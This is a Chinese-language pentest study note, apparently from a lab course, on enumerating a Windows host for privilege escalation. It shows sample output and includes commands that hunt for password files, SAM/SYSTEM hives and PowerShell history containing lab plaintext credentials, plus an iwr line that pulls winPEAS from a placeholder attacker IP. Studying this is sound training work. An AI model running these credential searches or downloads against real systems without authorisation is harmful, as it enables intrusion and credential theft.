# Windows 系統資訊與環境列舉

> [!abstract] 相關手法與主筆記連結
> - 提權主筆記：[[Windows 提權|Windows 提權實作筆記]]
> - 手法庫連結：[[windows-enumeration#💥 Windows 系統與敏感資訊列舉 (windows-enumeration)|Windows 系統與敏感資訊列舉]]、[[powershell-history#💥 PowerShell 歷史命令紀錄敏感資訊洩漏 (powershell-history)|PowerShell 歷史命令紀錄敏感資訊洩漏]]

---

# Windows 列舉

> [!tip] 延伸閱讀：[[windows-enumeration#💥 Windows 系統與敏感資訊列舉 (windows-enumeration)|Windows 系統與敏感資訊列舉]]

### 使用者名稱
```cmd
whoami
```
```cmd
C:\Users\dave>whoami
whoami
clientwk220\dave
```

### 使用者群組
```cmd
whoami /groups /fo list
```
```cmd
C:\Users\dave>whoami /groups /fo list
whoami /groups /fo list

GROUP INFORMATION
-----------------

Group Name: Everyone
Type:       Well-known group
SID:        S-1-1-0
Attributes: Mandatory group, Enabled by default, Enabled group

Group Name: CLIENTWK220\helpdesk
Type:       Alias
SID:        S-1-5-21-2309961351-4093026482-2223492918-1008
Attributes: Mandatory group, Enabled by default, Enabled group

Group Name: BUILTIN\Remote Desktop Users
Type:       Alias
SID:        S-1-5-32-555
Attributes: Mandatory group, Enabled by default, Enabled group

Group Name: BUILTIN\Users
Type:       Alias
SID:        S-1-5-32-545
Attributes: Mandatory group, Enabled by default, Enabled group
......
```
```cmd
net user dave
```
```cmd
C:\Users\dave>net user dave
net user dave
User name                    dave
Full Name                    dave
Comment                      dave

......

Local Group Memberships      *helpdesk             *Remote Desktop Users 
                             *Users                
Global Group memberships     *None                 
The command completed successfully.
```
> [!info]
> whoami /groups : 顯示目前 token 裡的所有群組（明確 + 隱含 + 系統自動）
> net user user : 只顯示使用者帳戶明確加入的本機群組

### 其他使用者
```powershell
powershell -c Get-LocalUser
```
```powershell
C:\Users\dave>powershell -c Get-LocalUser
powershell -c Get-LocalUser

Name               Enabled Description                                                                                 
----               ------- -----------                                                                                 
Administrator      False   Built-in account for administering the computer/domain                                      
BackupAdmin        True                                                                                                
dave               True    dave                                                                                        
daveadmin          True                                                                                                
DefaultAccount     False   A user account managed by the system.                                                       
Guest              False   Built-in account for guest access to the computer/domain                                    
offsec             True                                                                                                
steve              True                                                                                                
WDAGUtilityAccount False   A user account managed and used by the system for Windows Defender Application Guard scen...

```
```cmd
net user
```
```cmd
C:\Users\dave>net user
net user

User accounts for \\CLIENTWK220

-------------------------------------------------------------------------------
Administrator            BackupAdmin              dave                     
daveadmin                DefaultAccount           Guest                    
offsec                   steve                    WDAGUtilityAccount       
The command completed successfully.
```

### 其他群組
```powershell
powershell -c Get-LocalGroup
```
```powershell
C:\Users\dave>powershell -c Get-LocalGroup
powershell -c Get-LocalGroup

Name                                Description                                                                        
----                                -----------                                                                        
adminteam                           Members of this group are admins to all workstations on the second floor           
BackupUsers                                                                                                            
helpdesk                                                                                                               
Access Control Assistance Operators Members of this group can remotely query authorization attributes and permission...
Administrators                      Administrators have complete and unrestricted access to the computer/domain        
Backup Operators                    Backup Operators can override security restrictions for the sole purpose of back...
Cryptographic Operators             Members are authorized to perform cryptographic operations.                        
Device Owners                       Members of this group can change system-wide settings.                             
Distributed COM Users               Members are allowed to launch, activate and use Distributed COM objects on this ...
Event Log Readers                   Members of this group can read event logs from local machine                       
Guests                              Guests have the same access as members of the Users group by default, except for...
Hyper-V Administrators              Members of this group have complete and unrestricted access to all features of H...
IIS_IUSRS                           Built-in group used by Internet Information Services.                              
Network Configuration Operators     Members in this group can have some administrative privileges to manage configur...
Performance Log Users               Members of this group may schedule logging of performance counters, enable trace...
Performance Monitor Users           Members of this group can access performance counter data locally and remotely     
Power Users                         Power Users are included for backwards compatibility and possess limited adminis...
Remote Desktop Users                Members in this group are granted the right to logon remotely                      
Remote Management Users             Members of this group can access WMI resources over management protocols (such a...
Replicator                          Supports file replication in a domain                                              
System Managed Accounts Group       Members of this group are managed by the system.                                   
Users                               Users are prevented from making accidental or intentional system-wide changes an...
```
```cmd
net localgroup
```
```cmd
C:\Users\dave>net localgroup
net localgroup

Aliases for \\CLIENTWK220

-------------------------------------------------------------------------------
*Access Control Assistance Operators
*Administrators
*adminteam
*Backup Operators
*BackupUsers
*Cryptographic Operators
*Device Owners
*Distributed COM Users
*Event Log Readers
*Guests
*helpdesk
*Hyper-V Administrators
*IIS_IUSRS
*Network Configuration Operators
*Performance Log Users
*Performance Monitor Users
*Power Users
*Remote Desktop Users
*Remote Management Users
*Replicator
*System Managed Accounts Group
*Users
The command completed successfully.
```

### 其他群組成員
```powershell
powershell -c Get-LocalGroupMember Administrators
```
```powershell
C:\Users\dave>powershell -c Get-LocalGroupMember Administrators
powershell -c Get-LocalGroupMember Administrators

ObjectClass Name                      PrincipalSource
----------- ----                      ---------------
User        CLIENTWK220\Administrator Local          
User        CLIENTWK220\BackupAdmin   Local          
User        CLIENTWK220\daveadmin     Local          
User        CLIENTWK220\offsec        Local          
```
```cmd
net localgroup Administrators
```
```cmd
C:\Users\dave>net localgroup Administrators
net localgroup Administrators
Alias name     Administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
BackupAdmin
daveadmin
offsec
The command completed successfully.
```

### 系統資訊
```cmd
systeminfo
```
```cmd
C:\Users\dave> systeminfo
systeminfo

Host Name:                 CLIENTWK220
OS Name:                   Microsoft Windows 11 Pro
OS Version:                10.0.22621 N/A Build 22621
...
System Type:               x64-based PC
...
```

### 路由表
```cmd
route print
```
```cmd
C:\Users\dave>route print
route print
===========================================================================
Interface List
  4...00 50 56 ab 7c e3 ......vmxnet3 Ethernet Adapter
  1...........................Software Loopback Interface 1
===========================================================================

IPv4 Route Table
===========================================================================
Active Routes:
Network Destination        Netmask          Gateway       Interface  Metric
          0.0.0.0          0.0.0.0  192.168.243.254  192.168.243.220     16
        127.0.0.0        255.0.0.0         On-link         127.0.0.1    331
        127.0.0.1  255.255.255.255         On-link         127.0.0.1    331
  127.255.255.255  255.255.255.255         On-link         127.0.0.1    331
    192.168.243.0    255.255.255.0         On-link   192.168.243.220    271
  192.168.243.220  255.255.255.255         On-link   192.168.243.220    271
  192.168.243.255  255.255.255.255         On-link   192.168.243.220    271
        224.0.0.0        240.0.0.0         On-link         127.0.0.1    331
        224.0.0.0        240.0.0.0         On-link   192.168.243.220    271
  255.255.255.255  255.255.255.255         On-link         127.0.0.1    331
  255.255.255.255  255.255.255.255         On-link   192.168.243.220    271
===========================================================================
Persistent Routes:
  Network Address          Netmask  Gateway Address  Metric
          0.0.0.0          0.0.0.0  192.168.243.254       1
===========================================================================

IPv6 Route Table
===========================================================================
Active Routes:
 If Metric Network Destination      Gateway
  1    331 ::1/128                  On-link
  4    271 fe80::/64                On-link
  4    271 fe80::1ede:9f82:7f35:8c0a/128
                                    On-link
  1    331 ff00::/8                 On-link
  4    271 ff00::/8                 On-link
===========================================================================
Persistent Routes:
  None
```

### 網路連線
- 所有連線 + 監聽 + PID

    ```cmd
    # Windows
    netstat -ano
    
    # Linux
    netstat -anp
    ```
- tcp 監聽

    ```cmd
    # Windows
    netstat -p tcp -no | findstr LISTENING
    
    # Linux
    netstat -tlnp
    ```
    
### 應用程式
- 32位元

    ```powershell
    Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
    ```
- 64位元

    ```powershell
    Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
    ```
    
### 進程
```powershell
powershell -c "Get-Process"
```

### 尋找敏感資訊檔案
- KeePass

    ```powershell
    Get-ChildItem -Path C:\ -Filter *.kdbx -File -Recurse -ErrorAction SilentlyContinue
    ```
- 檔名包含 password
    ```powershell
    Get-ChildItem -Path C:\ -Filter *password* -Recurse -File -ErrorAction SilentlyContinue
    ```
    ```powershell
    Get-ChildItem -Path C:\ -Recurse -File -ErrorAction SilentlyContinue | Where-Object { $_.Name -like "*password*" }
    ```
    ```powershell
    Get-ChildItem -Path C:\ -Recurse -File -ErrorAction SilentlyContinue | Where-Object {$_.Name -match "password|cred|secret"}
    ```
    
- 檔名包含 `SAM,SYSTEM,SECURITY`，可用来解帳號資料
    ```powershell
    Get-ChildItem C:\ -Recurse -File -Include SAM,SYSTEM,SECURITY,*.save -ErrorAction SilentlyContinue
    ```
    ```powershell
    ls C:\ -file -i SAM,SYSTEM,SECURITY,*.save -r -ea 0
    ```
    
- 檔案內容包含 password
    ```powershell
    Get-ChildItem -Path C:\ -Recurse -File -ErrorAction SilentlyContinue | Select-String -Pattern "password"
    ```
    ```powershell
    Get-ChildItem C:\users -Recurse -File -ErrorAction SilentlyContinue | Select-String "password|ntlm"
    ```
- 應用程式設定檔
    ```powershell
    Get-ChildItem -Path C:\xampp -Include *.txt,*.ini -File -Recurse -ErrorAction SilentlyContinue
    ```
    ```powershell
    Get-ChildItem -Path C:\xampp -Recurse -File -ErrorAction SilentlyContinue | Where-Object { $_.Extension -in ".txt",".ini" }
    ```
    ```powershell
    Get-ChildItem -Path C:\xampp -Recurse -File -ErrorAction SilentlyContinue | Where-Object { $_.Name -match "pass|cred|secret|config" }
    ```
    - `-Filter` 只能接受「一個」pattern
    
        ```powershell
        Get-ChildItem -Path C:\xampp -Filter *.txt -File -Recurse -ErrorAction SilentlyContinue
        ```
        ```powershell
        Get-ChildItem -Path C:\xampp -Filter *.ini -File -Recurse -ErrorAction SilentlyContinue
        ```
- 使用者主目錄文件
    ```powershell
    Get-ChildItem -Path C:\Users\dave\ -Include *.txt,*.pdf,*.xls,*.xlsx,*.doc,*.docx -File -Recurse -ErrorAction SilentlyContinue
    ```
    
### 透過 Powershell 切換使用者

```powershell
runas /user:dave cmd
```
```powershell
PS C:\Users\steve> runas /user:dave cmd
Enter the password for dave:
Attempting to start cmd as user "CLIENTWK220\dave" ...
```

> [!info]
> 使用情景 : 
> 透過 rdp 登入 steve ，取得 dave 的 password ，但 dave 無法 rdp 登入 (不在 rdp 群組裡)

### Powershell 歷史紀錄

> [!tip] 延伸閱讀：[[powershell-history#💥 PowerShell 歷史命令紀錄敏感資訊洩漏 (powershell-history)|PowerShell 歷史命令紀錄敏感資訊洩漏]]

```powershell
Get-History
```
```powershell
(Get-PSReadlineOption).HistorySavePath
```
```powershell
PS C:\Users\dave> type C:\Users\dave\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
...
$PSVersionTable
Register-SecretVault -Name pwmanager -ModuleName SecretManagement.keepass -VaultParameters $VaultParams
Set-Secret -Name "Server02 Admin PW" -Secret "paperEarMonitor33@" -Vault pwmanager
cd C:\
ls
cd C:\xampp
ls
type passwords.txt
Clear-History
Start-Transcript -Path "C:\Users\Public\Transcripts\transcript01.txt"
Enter-PSSession -ComputerName CLIENTWK220 -Credential $cred
exit
Stop-Transcript
```
> [!info]
> Start-Transcript > 啟動 PowerShell 轉錄
> [!info]
> Enter-PSSession > 以 $cred (包含使用者名稱和密碼) 執行遠端 Powershell 
>
> 預設使用 WinRM 執行 > 取得 $cred 資訊 ，以 evil-einrm 登入
```powershell
PS C:\Users\dave> type C:\Users\Public\Transcripts\transcript01.txt
type C:\Users\Public\Transcripts\transcript01.txt
**********************
Windows PowerShell transcript start
Start time: 20220623081143
Username: CLIENTWK220\dave
RunAs User: CLIENTWK220\dave
Configuration Name: 
Machine: CLIENTWK220 (Microsoft Windows NT 10.0.22000.0)
Host Application: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
Process ID: 10336
PSVersion: 5.1.22000.282
...
**********************
Transcript started, output file is C:\Users\Public\Transcripts\transcript01.txt
PS C:\Users\dave> $password = ConvertTo-SecureString "qwertqwertqwert123!!" -AsPlainText -Force
PS C:\Users\dave> $cred = New-Object System.Management.Automation.PSCredential("daveadmin", $password)
PS C:\Users\dave> Enter-PSSession -ComputerName CLIENTWK220 -Credential $cred
PS C:\Users\dave> Stop-Transcript
**********************
Windows PowerShell transcript end
End time: 20220623081221
**********************
```

### 自動列舉

```bash
/usr/share/peass/winpeas/...
```
```powershell
powershell -c "iwr 'http://192.168.xx.xx:xxx/winpeas.exe' -o winpeas.exe"
```


---

## 🔗 資料來源 (References)
- [HackMD 原始筆記 - Windows 提權](https://hackmd.io/@5JVAxiEFSz-M2n3hGZoxgQ/r1N7roScbe)
